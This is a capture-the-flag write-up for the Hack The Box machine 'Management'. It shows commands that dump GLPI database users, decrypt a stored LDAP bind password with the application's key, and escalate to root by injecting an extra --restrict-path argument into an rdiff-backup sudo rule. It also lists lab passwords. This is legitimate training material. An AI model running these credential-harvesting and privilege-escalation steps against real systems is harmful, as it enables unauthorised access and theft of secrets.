# Hack The Box – Management

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green)
![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Status](https://img.shields.io/badge/Status-Rooted-success)

## Overview

**Management** is a Linux machine on Hack The Box that focuses on web application enumeration, credential discovery, LDAP configuration analysis, and Linux privilege escalation.

The initial foothold was obtained through an OpenAM vulnerability. Post-exploitation enumeration revealed a GLPI installation containing database credentials and an encrypted LDAP password. Using the application's encryption key, the LDAP password was recovered, which helped identify credentials for the local user Owen.

Privilege escalation was achieved by abusing the permitted `rdiff-backup` sudo configuration and its path restriction handling.

## Machine Information

| Category | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Management |
| Operating System | Linux |
| Initial User | openam |
| User Account | owen |
| Privilege Escalation | rdiff-backup |
| Initial Access | OpenAM |
| Final Access | root |

## 1. Enumeration

### Nmap Scan

```bash
sudo nmap -sV -sC 10.129.202.25
```

The scan revealed the following services:

- Port 22 – SSH
- Port 80 – HTTP
- Port 443 – HTTPS
- Port 4444 – Additional service
- Port 50389 – LDAP

The web services redirected to HTTPS and exposed the Management application.

### Host Configuration

Added the target hostnames to `/etc/hosts`:

```text
10.129.202.25 management.htb
10.129.202.25 sso.management.htb
```

## 2. Initial Access – OpenAM

The subdomain `sso.management.htb` exposed an OpenAM login interface.

Further enumeration of the OpenAM frontend and its endpoints helped identify the vulnerable application.

A vulnerability in OpenAM was used to obtain an initial shell.

Initial shell:

```bash
whoami
id
hostname
```

Result:

- User: `openam`
- Hostname: `management`

## 3. GLPI Enumeration

After obtaining the shell, searched for the GLPI installation:

```bash
find /opt -iname "*glpi*" 2>/dev/null
```

The installation was located at:

```text
/opt/glpi
```

Inspected the configuration directory:

```bash
ls -la /opt/glpi/config/
```

The following files were particularly important:

- `config_db.php`
- `glpicrypt.key`

### Database Credentials

Read the database configuration:

```bash
cat /opt/glpi/config/config_db.php
```

The configuration revealed:

| Field | Value |
|---|---|
| Database Host | 127.0.0.1 |
| Database User | glpi |
| Database | glpidb |
| Password | `8rhu0L6Pw4Y7` |

Connected to the database:

```bash
mysql -h 127.0.0.1 -u glpi -p'8rhu0L6Pw4Y7' glpidb -e "SHOW TABLES;"
```

Enumerated GLPI users:

```bash
mysql -h 127.0.0.1 -u glpi -p'8rhu0L6Pw4Y7' glpidb -e "SELECT id,name,password FROM glpi_users;"
```

## 4. LDAP Credential Discovery

Found the LDAP configuration in the database:

```bash
mysql -u glpi -p'8rhu0L6Pw4Y7' glpidb -e "SELECT * FROM glpi_authldaps;"
```

The LDAP configuration revealed:

- LDAP Host: `sso.management.htb`
- Bind DN: `cn=svc-glpi,ou=services,dc=management,dc=htb`
- Encrypted bind password

The encrypted password was stored using GLPI's encryption mechanism.

### Understanding GLPIKey

Located the encryption class:

```bash
find /opt/glpi -name 'GLPIKey.php' 2>/dev/null
```

Inspected the implementation:

```bash
sed -n '1,240p' /opt/glpi/src/GLPIKey.php
```

The application used:

- `glpicrypt.key`
- XChaCha20-Poly1305 authenticated encryption
- A 32-byte encryption key

Checked PHP support:

```bash
php -m | grep -i sodium
php -m | grep -i ldap
```

Used the GLPI encryption class to decrypt the LDAP password:

```bash
cd /opt/glpi

php -r 'require "vendor/autoload.php"; require "src/GLPIKey.php"; $key = new GLPIKey("/opt/glpi/config"); echo $key->decrypt("ENCRYPTED_PASSWORD"), PHP_EOL;'
```

Recovered LDAP service account password:

```text
WpczC40GhTbk
```

## 5. User Access – Owen

Enumeration revealed a local Linux account:

```bash
getent passwd owen
```

Output:

```text
owen:x:1000:1000:Owen Castellan:/home/owen:/bin/bash
```

The recovered password was used to authenticate to the machine through SSH:

```bash
ssh owen@TARGET_IP
```

After successful authentication, retrieved the user flag:

```bash
cat ~/user.txt
```

<details>
<summary>User flag</summary>

Store your own flag here. Never upload actual flags to a public repository.

</details>

## 6. Privilege Escalation – rdiff-backup

Checked Owen's sudo permissions:

```bash
sudo -l
```

The important entry was:

```text
(root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *
```

This indicated that Owen could execute `rdiff-backup` as root without a password.

Checked the installed version:

```bash
rdiff-backup --version
```

Version:

```text
2.2.6
```

Inspected the permitted backup directory:

```bash
ls -la /opt/backup
```

The important observation was the combination of:

- A sudo rule allowing additional arguments.
- A restricted backup path.
- `rdiff-backup` server mode.
- Read-only restriction handling.

### Exploiting the Restriction

The path restriction handling was abused by supplying another `--restrict-path` argument through the remote schema.

Command used:

```bash
rdiff-backup --remote-schema 'sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path %s' backup /::/root /tmp/root_backup
```

This started a backup operation from `/root` into:

```text
/tmp/root_backup
```

Verified the copied files:

```bash
ls -la /tmp/root_backup
```

The directory contained:

```text
root.txt
```

Retrieved the root flag:

```bash
cat /tmp/root_backup/root.txt
```

<details>
<summary>Root flag</summary>

Store your own flag here. Never upload actual flags to a public repository.

</details>

## 7. Important Concepts Learned

1. **Nmap Enumeration:** Identifying exposed ports and services.
2. **Virtual Host Enumeration:** Discovering applications hosted on subdomains.
3. **OpenAM:** Understanding authentication platforms and application vulnerabilities.
4. **Linux Enumeration:** Searching directories, files, users, and permissions.
5. **MySQL:** Extracting application configuration and user information.
6. **Cryptography:** Understanding encryption keys and XChaCha20-Poly1305 decryption.
7. **LDAP:** Understanding directory services and service-account credentials.
8. **SSH:** Using recovered credentials to access a local Linux account.
9. **Sudo Enumeration:** Identifying privileged commands available to a user.
10. **Linux Privilege Escalation:** Understanding argument handling and path restrictions in privileged backup utilities.

## 8. Conclusion

Management was a valuable machine for understanding how application configuration files, database credentials, encryption keys, and Linux permissions can combine to create security weaknesses.

The machine demonstrated the importance of proper secret management, secure application configuration, and strict validation of arguments passed to privileged utilities.

**Machine completed: User + Root.**

---

*Disclaimer: This write-up is for educational purposes and documents my own authorized Hack The Box lab experience. Sensitive credentials and flags should be redacted before publishing.*
